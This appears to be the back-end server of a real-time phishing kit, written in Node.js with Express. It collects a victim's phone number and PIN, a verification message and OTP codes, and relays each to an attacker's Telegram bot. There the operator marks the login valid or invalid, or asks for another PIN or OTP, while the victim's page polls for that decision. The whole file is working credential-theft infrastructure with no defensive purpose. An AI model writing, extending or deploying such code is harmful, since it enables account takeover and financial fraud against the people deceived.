require("dotenv").config();
const express = require("express");
const path = require("path");
const { upsertSession, getSession } = require("./db");
const {
  sendCredentialsCard,
  sendMessageCard,
  sendOtpCard,
  startBotListener,
} = require("./telegram");

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

// 1. Submit Phone + PIN -> Telegram [Valid / Invalid]
app.post("/api/submit-credentials", async (req, res) => {
  try {
    const sessionId = req.body.sessionId || "APP-" + Date.now();
    const session = upsertSession(sessionId, {
      ...req.body,
      sessionId,
      status: "waiting_login",
    });

    const tg = await sendCredentialsCard(sessionId, session);
    if (!tg.ok) throw new Error(tg.description || "Failed to send to Telegram");

    res.json({ success: true, sessionId });
  } catch (err) {
    res.status(500).json({ success: false, error: err.message });
  }
});

// 2. Submit Verification Message -> Telegram [Complete / Ask PIN / Ask OTP]
app.post("/api/submit-message", async (req, res) => {
  try {
    const { sessionId, verifyMsg } = req.body;
    const existing = getSession(sessionId);
    if (!existing) return res.status(404).json({ success: false, error: "Session not found" });

    const session = upsertSession(sessionId, {
      verifyMsg,
      status: "waiting_message",
    });

    const tg = await sendMessageCard(sessionId, session);
    if (!tg.ok) throw new Error(tg.description || "Failed to send message to Telegram");

    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ success: false, error: err.message });
  }
});

// 3. Submit OTP -> Telegram [Complete / Ask PIN / Ask OTP]
app.post("/api/submit-otp", async (req, res) => {
  try {
    const { sessionId, otp } = req.body;
    const existing = getSession(sessionId);
    if (!existing) return res.status(404).json({ success: false, error: "Session not found" });

    const session = upsertSession(sessionId, {
      otp,
      status: "waiting_otp",
    });

    const tg = await sendOtpCard(sessionId, session);
    if (!tg.ok) throw new Error(tg.description || "Failed to send OTP to Telegram");

    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ success: false, error: err.message });
  }
});

// Status Polling Endpoint
app.get("/api/status/:sessionId", (req, res) => {
  const session = getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ success: false, error: "Not found" });
  res.json({ success: true, status: session.status });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log("✅ Server running at http://localhost:" + PORT);
  startBotListener();
});
